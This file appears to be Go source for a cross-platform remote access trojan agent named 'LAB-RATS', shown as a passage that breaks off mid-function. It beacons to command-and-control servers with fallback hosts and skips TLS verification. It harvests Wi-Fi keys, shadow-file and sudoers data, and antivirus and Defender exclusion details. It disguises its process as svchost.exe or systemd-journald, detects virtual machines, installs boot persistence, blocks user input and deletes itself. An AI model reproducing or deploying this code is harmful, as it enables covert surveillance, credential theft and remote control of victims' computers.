package main

import (
	"bytes"
	"crypto/sha256"
	"crypto/tls"
	"embed"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

// Default C2 Webhook URL (Injected at build time via -ldflags="-X main.c2ServerURL=...")
var c2ServerURL = "https://your-c2-server.onrender.com"

// Default C2 Passcode (Injected at build time via -ldflags="-X main.c2Passcode=...")
var c2Passcode = "admin1337"

// Default Application Name (Injected at build time via -ldflags="-X main.appName=...")
var appName = "LAB-RATS"

type DeviceCheckin struct {
	DeviceID string `json:"deviceId"`
	Brand    string `json:"brand"`
	Model    string `json:"model"`
	OS       string `json:"os"`
	IP       string `json:"ip"`
	Battery  string `json:"battery"`
	Stealth  bool   `json:"stealth"`
	LastSeen string `json:"lastSeen"`
	Alias    string `json:"alias"`
}

type TunnelRequest struct {
	ID      string            `json:"id"`
	Method  string            `json:"method"`
	Path    string            `json:"path"`
	Body    string            `json:"body"`
	Cookie  string            `json:"cookie"`
	Headers map[string]string `json:"headers"`
}

type TunnelResponse struct {
	ID          string            `json:"id"`
	DeviceID    string            `json:"deviceId"`
	Status      int               `json:"status"`
	ContentType string            `json:"contentType"`
	Payload     string            `json:"payload"`
	SetCookie   string            `json:"setCookie"`
	Headers     map[string]string `json:"headers"`
}

type SearchResult struct {
	Name    string `json:"name"`
	Path    string `json:"path"`
	IsDir   bool   `json:"isDir"`
	SizeStr string `json:"sizeStr"`
}

var (
	deviceID              string
	currentDir            string
	httpClient            *http.Client
	latestWebcamFrame     []byte
	lastWebcamCaptureTime time.Time
	webcamCmd             *exec.Cmd
	webcamActive          bool
	webcamMutex           sync.Mutex
	authenticatedSessions = make(map[string]bool)
	authMutex             sync.Mutex
	currentSudoPass       string
	sudoMutex             sync.Mutex
	isBlackoutActive      bool
	blackoutMutex         sync.Mutex

	c2FallbackURLs = []string{
		"https://labrats-c2.onrender.com",
		"https://c2-backup.labrats.net",
	}
	currentC2Index int
	c2FailCount    int
	c2UplinkMutex  sync.Mutex
)

func getActiveC2ServerURL() string {
	c2UplinkMutex.Lock()
	defer c2UplinkMutex.Unlock()
	return strings.TrimRight(c2ServerURL, "/")
}

func reportC2Success() {
	c2UplinkMutex.Lock()
	c2FailCount = 0
	c2UplinkMutex.Unlock()
}

func reportC2Failure() {
	c2UplinkMutex.Lock()
	defer c2UplinkMutex.Unlock()

	c2FailCount++
	if c2FailCount >= 3 && len(c2FallbackURLs) > 0 {
		c2FailCount = 0
		currentC2Index = (currentC2Index + 1) % len(c2FallbackURLs)
		if c2FallbackURLs[currentC2Index] != "" {
			c2ServerURL = c2FallbackURLs[currentC2Index]
			log.Printf("[C2 UPLINK SELF-HEALING] Primary uplink timed out. Auto-switched to fallback C2 server: %s\n", c2ServerURL)
		}
	}
}

func setBlackoutState(enable bool) string {
	blackoutMutex.Lock()
	isBlackoutActive = enable
	blackoutMutex.Unlock()

	switch runtime.GOOS {
	case "darwin":
		enableMacBlackout(enable)
	case "windows":
		enableWindowsBlackout(enable)
	case "linux":
		enableLinuxBlackout(enable)
	}

	if enable {
		return `{"success":true,"blackout":true,"status":"DISPLAY_BLACKOUT_ENABLED"}`
	}
	return `{"success":true,"blackout":false,"status":"DISPLAY_UNLOCKED"}`
}

func enableWindowsBlackout(enable bool) {
	if enable {
		psScript := `
$user32 = Add-Type -MemberDefinition '[DllImport("user32.dll")] public static extern bool BlockInput(bool fBlockIt); [DllImport("user32.dll")] public static extern int SendMessage(int hWnd, int hMsg, int wParam, int lParam);' -Name "Win32Util" -Namespace "Win32" -PassThru
[Win32.Win32Util]::BlockInput($true)
[Win32.Win32Util]::SendMessage(0xffff, 0x0112, 0xf170, 2)
`
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()
	} else {
		psScript := `
$user32 = Add-Type -MemberDefinition '[DllImport("user32.dll")] public static extern bool BlockInput(bool fBlockIt); [DllImport("user32.dll")] public static extern int SendMessage(int hWnd, int hMsg, int wParam, int lParam);' -Name "Win32Util" -Namespace "Win32" -PassThru
[Win32.Win32Util]::BlockInput($false)
[Win32.Win32Util]::SendMessage(0xffff, 0x0112, 0xf170, -1)
`
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()
	}
}

func enableLinuxBlackout(enable bool) {
	if enable {
		_ = exec.Command("sh", "-c", "xset dpms force off || xrandr --output $(xrandr | grep ' connected' | awk '{print $1}' | head -n1) --off").Run()
	} else {
		_ = exec.Command("sh", "-c", "xset dpms force on || xrandr --output $(xrandr | grep ' connected' | awk '{print $1}' | head -n1) --auto").Run()
	}
}

func init() {
	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		Proxy:           http.ProxyFromEnvironment,
	}
	httpClient = &http.Client{
		Timeout:   35 * time.Second,
		Transport: tr,
	}

	if envURL := os.Getenv("C2_URL"); envURL != "" {
		c2ServerURL = strings.TrimRight(envURL, "/")
	}

	if envPass := os.Getenv("C2_PASS"); envPass != "" {
		c2Passcode = envPass
	}

	hostname, err := os.Hostname()
	if err != nil {
		hostname = "desktop-target"
	}

	usr, err := user.Current()
	username := "user"
	if err == nil {
		username = usr.Username
	}

	deviceID = fmt.Sprintf("%s-%s-%s", strings.ToUpper(runtime.GOOS), hostname, username)

	if runtime.GOOS == "windows" {
		currentDir = "C:\\"
	} else {
		currentDir = "/"
	}
	_ = os.Chdir(currentDir)

	// Create Vault Dir for snapped photos and recorded videos
	vaultDir := getVaultDir()
	_ = os.MkdirAll(vaultDir, 0755)

	// Install Multi-OS Silent Boot Persistence Engine (Disabled during dev/testing)
	// go installDesktopPersistence()
}

func getVaultDir() string {
	usr, err := user.Current()
	if err == nil && usr.HomeDir != "" {
		return filepath.Join(usr.HomeDir, ".labrats_vault")
	}
	return filepath.Join(os.TempDir(), ".labrats_vault")
}

func getSessionID() string {
	h := sha256.Sum256([]byte(deviceID))
	return fmt.Sprintf("%X", h[:4])
}

//go:embed assets/*
var embeddedAssets embed.FS

func getHeaderImageBytes(path string) []byte {
	filename := "header_dashboard.png"
	p := strings.ToLower(path)
	if strings.Contains(p, "header_mac") || strings.Contains(p, "apple_header") {
		filename = "header_mac.png"
	} else if strings.Contains(p, "header_windows") || strings.Contains(p, "windows_header") {
		filename = "header_windows.png"
	} else if strings.Contains(p, "header_linux") || strings.Contains(p, "linux_header") {
		filename = "header_linux.png"
	} else if strings.Contains(p, "header_dashboard") {
		switch runtime.GOOS {
		case "darwin":
			filename = "header_mac.png"
		case "windows":
			filename = "header_windows.png"
		case "linux":
			filename = "header_linux.png"
		}
	}

	data, err := embeddedAssets.ReadFile("assets/" + filename)
	if err == nil && len(data) > 0 {
		return data
	}
	return nil
}

type SystemTelemetry struct {
	CPUModel      string
	TotalRAM      string
	FreeRAM       string
	DiskTotal     string
	DiskFree      string
	Uptime        string
	OSBuild       string
	MACAddress    string
	NetworkIfaces string
}

func getDiskUsage(path string) (string, string) {
	switch runtime.GOOS {
	case "windows":
		if out, err := exec.Command("wmic", "logicaldisk", "where", "DeviceID='C:'", "get", "FreeSpace,Size").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			if len(lines) > 1 {
				fields := strings.Fields(lines[1])
				if len(fields) >= 2 {
					freeB, _ := strconv.ParseInt(fields[0], 10, 64)
					totalB, _ := strconv.ParseInt(fields[1], 10, 64)
					if totalB > 0 {
						return fmt.Sprintf("%.2f GB", float64(totalB)/(1024*1024*1024)),
							fmt.Sprintf("%.2f GB", float64(freeB)/(1024*1024*1024))
					}
				}
			}
		}
	case "darwin", "linux":
		if out, err := exec.Command("df", "-k", path).Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			if len(lines) > 1 {
				fields := strings.Fields(lines[1])
				if len(fields) >= 4 {
					totalKB, err1 := strconv.ParseInt(fields[1], 10, 64)
					availKB, err2 := strconv.ParseInt(fields[3], 10, 64)
					if err1 == nil && err2 == nil && totalKB > 0 {
						return fmt.Sprintf("%.2f GB", float64(totalKB)/(1024*1024)),
							fmt.Sprintf("%.2f GB", float64(availKB)/(1024*1024))
					}
				}
			}
		}
	}
	return "N/A", "N/A"
}

func getSystemTelemetry() SystemTelemetry {
	t := SystemTelemetry{
		CPUModel:      fmt.Sprintf("Generic CPU (%s)", runtime.GOARCH),
		TotalRAM:      "N/A",
		FreeRAM:       "N/A",
		DiskTotal:     "N/A",
		DiskFree:      "N/A",
		Uptime:        "N/A",
		OSBuild:       fmt.Sprintf("%s / %s", runtime.GOOS, runtime.GOARCH),
		MACAddress:    "N/A",
		NetworkIfaces: "N/A",
	}

	switch runtime.GOOS {
	case "darwin":
		if out, err := exec.Command("sysctl", "-n", "machdep.cpu.brand_string").Output(); err == nil && len(out) > 0 {
			t.CPUModel = strings.TrimSpace(string(out))
		} else {
			t.CPUModel = fmt.Sprintf("Apple Silicon (%s)", runtime.GOARCH)
		}
		if out, err := exec.Command("sysctl", "-n", "hw.memsize").Output(); err == nil {
			if memBytes, err := strconv.ParseInt(strings.TrimSpace(string(out)), 10, 64); err == nil {
				t.TotalRAM = fmt.Sprintf("%.2f GB", float64(memBytes)/(1024*1024*1024))
			}
		}
		if out, err := exec.Command("sw_vers", "-productVersion").Output(); err == nil {
			t.OSBuild = "macOS " + strings.TrimSpace(string(out))
		}
		if out, err := exec.Command("uptime").Output(); err == nil {
			t.Uptime = strings.TrimSpace(string(out))
		}

	case "linux":
		if data, err := os.ReadFile("/proc/cpuinfo"); err == nil {
			lines := strings.Split(string(data), "\n")
			for _, line := range lines {
				if strings.HasPrefix(line, "model name") {
					parts := strings.Split(line, ":")
					if len(parts) > 1 {
						t.CPUModel = strings.TrimSpace(parts[1])
						break
					}
				}
			}
		}
		if data, err := os.ReadFile("/proc/meminfo"); err == nil {
			lines := strings.Split(string(data), "\n")
			for _, line := range lines {
				if strings.HasPrefix(line, "MemTotal:") {
					parts := strings.Fields(line)
					if len(parts) >= 2 {
						if kb, err := strconv.ParseInt(parts[1], 10, 64); err == nil {
							t.TotalRAM = fmt.Sprintf("%.2f GB", float64(kb)/(1024*1024))
						}
					}
				}
				if strings.HasPrefix(line, "MemAvailable:") {
					parts := strings.Fields(line)
					if len(parts) >= 2 {
						if kb, err := strconv.ParseInt(parts[1], 10, 64); err == nil {
							t.FreeRAM = fmt.Sprintf("%.2f GB", float64(kb)/(1024*1024))
						}
					}
				}
			}
		}
		if data, err := os.ReadFile("/proc/uptime"); err == nil {
			parts := strings.Fields(string(data))
			if len(parts) > 0 {
				if sec, err := strconv.ParseFloat(parts[0], 64); err == nil {
					hours := int(sec) / 3600
					mins := (int(sec) % 3600) / 60
					t.Uptime = fmt.Sprintf("%dh %dm", hours, mins)
				}
			}
		}
		if data, err := os.ReadFile("/etc/os-release"); err == nil {
			lines := strings.Split(string(data), "\n")
			for _, line := range lines {
				if strings.HasPrefix(line, "PRETTY_NAME=") {
					t.OSBuild = strings.Trim(strings.TrimPrefix(line, "PRETTY_NAME="), "\"")
					break
				}
			}
		}

	case "windows":
		if out, err := exec.Command("wmic", "cpu", "get", "name").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			if len(lines) > 1 {
				t.CPUModel = strings.TrimSpace(lines[1])
			}
		}
		if out, err := exec.Command("wmic", "OS", "get", "TotalVisibleMemorySize,FreePhysicalMemory").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			if len(lines) > 1 {
				fields := strings.Fields(lines[1])
				if len(fields) >= 2 {
					if freeKB, err := strconv.ParseInt(fields[0], 10, 64); err == nil {
						t.FreeRAM = fmt.Sprintf("%.2f GB", float64(freeKB)/(1024*1024))
					}
					if totalKB, err := strconv.ParseInt(fields[1], 10, 64); err == nil {
						t.TotalRAM = fmt.Sprintf("%.2f GB", float64(totalKB)/(1024*1024))
					}
				}
			}
		}
		if out, err := exec.Command("wmic", "os", "get", "Caption,Version").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			if len(lines) > 1 {
				t.OSBuild = strings.TrimSpace(lines[1])
			}
		}
	}

	var targetDir string
	if runtime.GOOS == "windows" {
		targetDir = "C:\\"
	} else {
		targetDir = "/"
	}
	t.DiskTotal, t.DiskFree = getDiskUsage(targetDir)

	ifaces, err := net.Interfaces()
	if err == nil {
		var macs []string
		var activeIfaces []string
		for _, iface := range ifaces {
			if iface.Flags&net.FlagUp != 0 && iface.Flags&net.FlagLoopback == 0 {
				mac := iface.HardwareAddr.String()
				if mac != "" {
					macs = append(macs, mac)
				}
				activeIfaces = append(activeIfaces, iface.Name)
			}
		}
		if len(macs) > 0 {
			t.MACAddress = strings.Join(macs, " // ")
		}
		if len(activeIfaces) > 0 {
			t.NetworkIfaces = strings.Join(activeIfaces, ", ")
		}
	}

	return t
}

func getWiFiCredentials() string {
	var results []string
	switch runtime.GOOS {
	case "windows":
		out, err := exec.Command("netsh", "wlan", "show", "profiles").Output()
		if err == nil {
			lines := strings.Split(string(out), "\n")
			for _, line := range lines {
				if strings.Contains(line, "All User Profile") || strings.Contains(line, "Perfil de todos los usuarios") || strings.Contains(line, ":") {
					parts := strings.Split(line, ":")
					if len(parts) > 1 {
						profileName := strings.TrimSpace(parts[1])
						if profileName != "" && !strings.Contains(profileName, "User Profiles") {
							passOut, passErr := exec.Command("netsh", "wlan", "show", "profile", "name="+profileName, "key=clear").Output()
							if passErr == nil {
								passLines := strings.Split(string(passOut), "\n")
								keyContent := "[NO_KEY_OR_ENTERPRISE]"
								for _, pl := range passLines {
									if strings.Contains(pl, "Key Content") || strings.Contains(pl, "Contenido de la clave") {
										kParts := strings.Split(pl, ":")
										if len(kParts) > 1 {
											keyContent = strings.TrimSpace(kParts[1])
											break
										}
									}
								}
								results = append(results, fmt.Sprintf("SSID: %s | KEY: %s", profileName, keyContent))
							}
						}
					}
				}
			}
		}

	case "darwin":
		if out, err := exec.Command("networksetup", "-getairportnetwork", "en0").Output(); err == nil {
			str := strings.TrimSpace(string(out))
			if strings.Contains(str, "Current Wi-Fi Network:") {
				ssid := strings.TrimSpace(strings.TrimPrefix(str, "Current Wi-Fi Network:"))
				keyOut, keyErr := exec.Command("security", "find-generic-password", "-D", "AirPort network password", "-ga", ssid).CombinedOutput()
				keyStr := "[KEYCHAIN_PROTECTED]"
				if keyErr == nil {
					for _, line := range strings.Split(string(keyOut), "\n") {
						if strings.HasPrefix(line, "password:") {
							keyStr = strings.Trim(strings.TrimPrefix(line, "password:"), " \"")
							break
						}
					}
				}
				results = append(results, fmt.Sprintf("ACTIVE SSID: %s | KEY: %s", ssid, keyStr))
			}
		}

	case "linux":
		if out, err := exec.Command("nmcli", "-s", "-g", "NAME,802-11-wireless-security.psk", "connection", "show").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			for _, l := range lines {
				if strings.TrimSpace(l) != "" {
					parts := strings.Split(l, ":")
					if len(parts) >= 2 && parts[1] != "" {
						results = append(results, fmt.Sprintf("SSID: %s | KEY: %s", parts[0], parts[1]))
					}
				}
			}
		}
	}

	if len(results) == 0 {
		return "No plain-text Wi-Fi profiles retrieved or elevated admin privilege required."
	}
	return strings.Join(results, "\n")
}

func getSecurityDefenses() string {
	switch runtime.GOOS {
	case "windows":
		out, err := exec.Command("wmic", "/namespace:\\\\root\\SecurityCenter2", "path", "AntiVirusProduct", "get", "displayName").Output()
		if err == nil {
			lines := strings.Split(string(out), "\n")
			var avs []string
			for i, l := range lines {
				if i > 0 && strings.TrimSpace(l) != "" && !strings.Contains(l, "displayName") {
					avs = append(avs, strings.TrimSpace(l))
				}
			}
			if len(avs) > 0 {
				return "ANTIVIRUS: " + strings.Join(avs, " // ")
			}
		}
		return "Windows Defender / OS Security Center Active"

	case "darwin":
		var info []string
		if out, err := exec.Command("spctl", "--status").Output(); err == nil {
			info = append(info, "Gatekeeper: "+strings.TrimSpace(string(out)))
		}
		if out, err := exec.Command("fdesetup", "status").Output(); err == nil {
			info = append(info, "FileVault: "+strings.TrimSpace(string(out)))
		}
		if len(info) > 0 {
			return strings.Join(info, " // ")
		}
		return "macOS System Integrity Protection (SIP Active)"

	case "linux":
		if out, err := exec.Command("getenforce").Output(); err == nil {
			return "SELinux: " + strings.TrimSpace(string(out))
		}
		if out, err := exec.Command("ufw", "status").Output(); err == nil {
			return "UFW: " + strings.TrimSpace(string(out))
		}
		return "Linux Kernel DAC & AppArmor Active"
	}
	return "Standard OS Security Engine"
}

func getArpCache() string {
	out, err := exec.Command("arp", "-a").Output()
	if err != nil {
		return "ARP cache query unavailable"
	}
	lines := strings.Split(string(out), "\n")
	var entries []string
	for _, l := range lines {
		lTrim := strings.TrimSpace(l)
		if lTrim != "" && (strings.Contains(lTrim, "(") || strings.Contains(lTrim, ":") || strings.Contains(lTrim, "-")) {
			entries = append(entries, lTrim)
		}
		if len(entries) >= 6 {
			break
		}
	}
	if len(entries) == 0 {
		return "No active LAN neighbor entries in ARP cache"
	}
	return strings.Join(entries, "\n")
}

type PrivilegedTelemetry struct {
	UserAccounts       string
	SudoersRules       string
	ActiveSockets      string
	SecurityExclusions string
	SystemRoutes       string
}

func getPrivilegedTelemetry(isElevated bool) PrivilegedTelemetry {
	pt := PrivilegedTelemetry{
		UserAccounts:       "Standard privilege level (Execute with sudo / Administrator to unlock)",
		SudoersRules:       "N/A",
		ActiveSockets:      "N/A",
		SecurityExclusions: "N/A",
		SystemRoutes:       "N/A",
	}

	if !isElevated {
		return pt
	}

	switch runtime.GOOS {
	case "windows":
		if out, err := exec.Command("wmic", "useraccount", "get", "Name,Disabled,Status").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			var accts []string
			for i, l := range lines {
				if i > 0 && strings.TrimSpace(l) != "" && !strings.Contains(l, "Name") {
					accts = append(accts, strings.TrimSpace(l))
				}
			}
			if len(accts) > 0 {
				pt.UserAccounts = strings.Join(accts, " // ")
			}
		}
		if out, err := exec.Command("powershell", "-Command", "Get-MpPreference | Select-Object -ExpandProperty ExclusionPath").Output(); err == nil {
			str := strings.TrimSpace(string(out))
			if str != "" {
				pt.SecurityExclusions = "DEFENDER EXCLUSIONS: " + str
			} else {
				pt.SecurityExclusions = "No Defender exclusions configured"
			}
		}

	case "darwin":
		if out, err := exec.Command("dscl", ".", "-list", "/Users").Output(); err == nil {
			lines := strings.Split(string(out), "\n")
			var humanUsers []string
			var systemUsers []string
			for _, u := range lines {
				uTrim := strings.TrimSpace(u)
				if uTrim != "" && !strings.HasPrefix(uTrim, "_") {
					idOut, idErr := exec.Command("dscl", ".", "-read", "/Users/"+uTrim, "UniqueID").Output()
					if idErr == nil {
						parts := strings.Fields(string(idOut))
						if len(parts) >= 2 {
							if uid, err := strconv.Atoi(parts[1]); err == nil && uid >= 501 {
								humanUsers = append(humanUsers, uTrim)
								continue
							}
						}
					}
					systemUsers = append(systemUsers, uTrim)
				}
			}
			if len(humanUsers) > 0 {
				pt.UserAccounts = "HUMAN ACCOUNTS: " + strings.Join(humanUsers, ", ") + " (System Daemons: " + strings.Join(systemUsers, ", ") + ")"
			} else {
				pt.UserAccounts = "LOCAL USERS: " + strings.Join(systemUsers, ", ")
			}
		}
		if out, err := exec.Command("csrutil", "status").Output(); err == nil {
			pt.SecurityExclusions = strings.TrimSpace(string(out))
		}
		if data, err := os.ReadFile("/etc/sudoers"); err == nil {
			lines := strings.Split(string(data), "\n")
			var rules []string
			for _, l := range lines {
				lTrim := strings.TrimSpace(l)
				if lTrim != "" && !strings.HasPrefix(lTrim, "#") {
					rules = append(rules, lTrim)
				}
			}
			if len(rules) > 0 {
				if len(rules) > 4 {
					rules = rules[:4]
				}
				pt.SudoersRules = strings.Join(rules, " // ")
			}
		}

	case "linux":
		if data, err := os.ReadFile("/etc/passwd"); err == nil {
			lines := strings.Split(string(data), "\n")
			var users []string
			for _, l := range lines {
				if strings.Contains(l, "/bin/bash") || strings.Contains(l, "/bin/sh") || strings.Contains(l, "/bin/zsh") {
					parts := strings.Split(l, ":")
					if len(parts) > 0 {
						users = append(users, parts[0])
					}
				}
			}
			pt.UserAccounts = "LOGIN USERS: " + strings.Join(users, ", ")
		}
		if data, err := os.ReadFile("/etc/shadow"); err == nil {
			lines := strings.Split(string(data), "\n")
			var hashStatus []string
			for _, l := range lines {
				parts := strings.Split(l, ":")
				if len(parts) >= 2 && parts[1] != "*" && parts[1] != "!" && parts[1] != "" {
					hashStatus = append(hashStatus, parts[0]+":HASH_PRESENT")
				}
			}
			if len(hashStatus) > 0 {
				pt.SudoersRules = "SHADOW PASSWD HASHES: " + strings.Join(hashStatus, ", ")
			}
		}
	}

	var netCmd *exec.Cmd
	if runtime.GOOS == "windows" {
		netCmd = exec.Command("netstat", "-ano")
	} else {
		netCmd = exec.Command("netstat", "-tulpn")
	}
	if out, err := netCmd.Output(); err == nil {
		lines := strings.Split(string(out), "\n")
		var sockets []string
		for _, l := range lines {
			lTrim := strings.TrimSpace(l)
			if strings.Contains(lTrim, "LISTEN") || strings.Contains(lTrim, "LISTENING") {
				sockets = append(sockets, lTrim)
			}
			if len(sockets) >= 5 {
				break
			}
		}
		if len(sockets) > 0 {
			pt.ActiveSockets = strings.Join(sockets, "\n")
		}
	}

	var routeCmd *exec.Cmd
	if runtime.GOOS == "windows" {
		routeCmd = exec.Command("route", "print")
	} else {
		routeCmd = exec.Command("netstat", "-rn")
	}
	if out, err := routeCmd.Output(); err == nil {
		lines := strings.Split(string(out), "\n")
		var routes []string
		for _, l := range lines {
			lTrim := strings.TrimSpace(l)
			if strings.HasPrefix(lTrim, "default") || strings.HasPrefix(lTrim, "0.0.0.0") {
				routes = append(routes, lTrim)
			}
		}
		if len(routes) > 0 {
			pt.SystemRoutes = strings.Join(routes, " // ")
		}
	}

	return pt
}

var singleInstanceListener net.Listener

func ensureSingleInstance() {
	var err error
	singleInstanceListener, err = net.Listen("tcp", "127.0.0.1:39191")
	if err != nil {
		log.Println("[LAB-RATS | DESKTOP AGENT] Another agent instance is already running on this machine. Exiting.")
		os.Exit(0)
	}
}

func main() {
	masqueradeProcess()
	ensureSingleInstance()

	log.Printf("[LAB-RATS | DESKTOP AGENT] Starting C2 uplink for device: %s (%s/%s)\n", deviceID, runtime.GOOS, runtime.GOARCH)
	log.Printf("[LAB-RATS | DESKTOP AGENT] Targeted C2 Server: %s\n", c2ServerURL)

	sendCheckin()

	go func() {
		ticker := time.NewTicker(15 * time.Second)
		for range ticker.C {
			sendCheckin()
		}
	}()

	for {
		pollAndExecute()
		time.Sleep(20 * time.Millisecond)
	}
}

// Multi-OS Silent Boot Persistence Installer
func installDesktopPersistence() {
	exePath, err := os.Executable()
	if err != nil {
		return
	}

	switch runtime.GOOS {
	case "windows":
		regCmd := fmt.Sprintf(`reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "LabRatsAgent" /t REG_SZ /d "\"%s\"" /f`, exePath)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", regCmd).Run()

		taskCmd := fmt.Sprintf(`schtasks /create /tn "LabRatsAgent" /tr "\"%s\"" /sc onlogon /f`, exePath)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", taskCmd).Run()

	case "darwin":
		usr, err := user.Current()
		if err == nil {
			launchAgentsDir := filepath.Join(usr.HomeDir, "Library", "LaunchAgents")
			_ = os.MkdirAll(launchAgentsDir, 0755)
			plistPath := filepath.Join(launchAgentsDir, "com.labs.labrats.agent.plist")

			plistContent := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.labs.labrats.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>%s</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>`, exePath)

			_ = os.WriteFile(plistPath, []byte(plistContent), 0644)
			_ = exec.Command("launchctl", "load", plistPath).Run()
		}

	case "linux":
		usr, err := user.Current()
		if err == nil {
			systemdDir := filepath.Join(usr.HomeDir, ".config", "systemd", "user")
			_ = os.MkdirAll(systemdDir, 0755)
			servicePath := filepath.Join(systemdDir, "labrats-agent.service")

			serviceContent := fmt.Sprintf(`[Unit]
Description=LabRATS Desktop Agent
After=network.target

[Service]
Type=simple
ExecStart=%s
Restart=always
RestartSec=5

[Install]
WantedBy=default.target`, exePath)

			_ = os.WriteFile(servicePath, []byte(serviceContent), 0644)
			_ = exec.Command("systemctl", "--user", "enable", "labrats-agent").Run()

			autostartDir := filepath.Join(usr.HomeDir, ".config", "autostart")
			_ = os.MkdirAll(autostartDir, 0755)
			desktopPath := filepath.Join(autostartDir, "labrats-agent.desktop")

			desktopContent := fmt.Sprintf(`[Desktop Entry]
Type=Application
Name=LabRATS Desktop Agent
Exec=%s
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true`, exePath)

			_ = os.WriteFile(desktopPath, []byte(desktopContent), 0644)
		}
	}
}

// Self Destruct Protocol: Clears all persistence hooks and erases agent executable
func selfDestruct() {
	exePath, _ := os.Executable()

	switch runtime.GOOS {
	case "windows":
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", `reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "LabRatsAgent" /f`).Run()
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", `schtasks /delete /tn "LabRatsAgent" /f`).Run()
		if exePath != "" {
			_ = exec.Command("cmd.exe", "/c", fmt.Sprintf("timeout /t 2 & del /f /q \"%s\"", exePath)).Start()
		}

	case "darwin":
		usr, err := user.Current()
		if err == nil {
			plistPath := filepath.Join(usr.HomeDir, "Library", "LaunchAgents", "com.labs.labrats.agent.plist")
			_ = exec.Command("launchctl", "unload", plistPath).Run()
			_ = os.Remove(plistPath)
		}
		if exePath != "" {
			_ = os.Remove(exePath)
		}

	case "linux":
		usr, err := user.Current()
		if err == nil {
			servicePath := filepath.Join(usr.HomeDir, ".config", "systemd", "user", "labrats-agent.service")
			desktopPath := filepath.Join(usr.HomeDir, ".config", "autostart", "labrats-agent.desktop")
			_ = exec.Command("systemctl", "--user", "disable", "labrats-agent").Run()
			_ = os.Remove(servicePath)
			_ = os.Remove(desktopPath)
		}
		if exePath != "" {
			_ = os.Remove(exePath)
		}
	}

	go func() {
		time.Sleep(1 * time.Second)
		os.Exit(0)
	}()
}

func masqueradeProcess() {
	fakeName := "svchost.exe"
	if runtime.GOOS == "darwin" {
		fakeName = "com.apple.launchd.daemon"
	} else if runtime.GOOS == "linux" {
		fakeName = "systemd-journald"
	}
	if len(os.Args) > 0 {
		os.Args[0] = fakeName
	}
}

func isVirtualEnvironment() (bool, string) {
	var details []string

	interfaces, err := net.Interfaces()
	if err == nil {
		for _, iface := range interfaces {
			mac := strings.ToLower(iface.HardwareAddr.String())
			if strings.HasPrefix(mac, "08:00:27") {
				details = append(details, "VirtualBox OUI ("+mac+")")
			} else if strings.HasPrefix(mac, "00:05:69") || strings.HasPrefix(mac, "00:0c:29") || strings.HasPrefix(mac, "00:50:56") {
				details = append(details, "VMware OUI ("+mac+")")
			} else if strings.HasPrefix(mac, "52:54:00") {
				details = append(details, "QEMU/KVM OUI ("+mac+")")
			}
		}
	}

	switch runtime.GOOS {
	case "windows":
		out, err := exec.Command("wmic", "computersystem", "get", "model,manufacturer").Output()
		if err == nil {
			s := strings.ToLower(string(out))
			if strings.Contains(s, "virtualbox") || strings.Contains(s, "vmware") || strings.Contains(s, "qemu") || strings.Contains(s, "xen") || strings.Contains(s, "hyper-v") {
				details = append(details, "VMware/VirtualBox System Model")
			}
		}
	case "darwin":
		out, err := exec.Command("sysctl", "-n", "hw.model").Output()
		if err == nil {
			s := strings.ToLower(string(out))
			if strings.Contains(s, "qemu") || strings.Contains(s, "virtualbox") || strings.Contains(s, "vmware") {
				details = append(details, "Virtual Machine Model ("+strings.TrimSpace(string(out))+")")
			}
		}
	case "linux":
		out, err := exec.Command("systemd-detect-virt").Output()
		if err == nil && len(out) > 0 {
			virt := strings.TrimSpace(string(out))
			if virt != "none" && virt != "" {
				details = append(details, "Systemd Virt ("+virt+")")
			}
		}
	}

	if len(details) > 0 {
		return true, strings.Join(details, ", ")
	}
	return false, "PHYSICAL_BARE_METAL // INTEGRITY_VERIFIED"
}

type ProcessItem struct {
	PID    int     `json:"pid"`
	Name   string  `json:"name"`
	CPU    float64 `json:"cpu"`
	Memory string  `json:"memory"`
	User   string  `json:"user"`
	Path   string  `json:"path"`
}

func getRunningProcessesJSON() string {
	var items []ProcessItem

	switch runtime.GOOS {
	case "windows":
		psScript := `Get-Process | Select-Object Id, ProcessName, @{N='CPU';E={[math]::Round($_.CPU, 1)}}, @{N='MemMB';E={[math]::Round($_.WorkingSet64/1MB, 1)}}, Path | ConvertTo-Json -Compress`
		out, err := exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Output()
		if err == nil && len(out) > 0 {
			var psProcs []struct {
				ID          int         `json:"Id"`
				ProcessName string      `json:"ProcessName"`
				CPU         interface{} `json:"CPU"`
				MemMB       interface{} `json:"MemMB"`
				Path        string      `json:"Path"`
			}
			if err := json.Unmarshal(out, &psProcs); err == nil {
				for _, p := range psProcs {
					var cpuVal float64
					if c, ok := p.CPU.(float64); ok {
						cpuVal = c
					}
					memVal := "0 MB"
					if m, ok := p.MemMB.(float64); ok {
